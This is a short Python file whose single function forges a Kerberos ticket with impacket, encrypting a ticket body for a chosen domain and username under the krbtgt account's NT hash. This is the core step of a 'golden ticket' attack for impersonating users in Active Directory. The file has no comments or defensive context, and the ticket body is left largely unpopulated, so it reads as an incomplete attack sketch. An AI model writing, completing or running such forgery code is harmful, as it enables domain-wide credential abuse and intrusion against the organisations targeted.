import os
from pyasn1.codec.der import encoder as der_enc
from impacket.krb5.asn1 import EncTicketPart, Ticket
from impacket.krb5.crypto import Key, _enctype_table


def forge(domain, username, krbtgt_nthash):
    krbtgt_key = Key(23, bytes.fromhex(krbtgt_nthash))
    enc_ticket = EncTicketPart()
    enc_ticket["crealm"] = domain.upper()
    enc_ticket["cname"]["name-string"][0] = username
    body = der_enc.encode(enc_ticket)
    cipher = _enctype_table[23]
    return cipher.encrypt(krbtgt_key, 2, body, None)
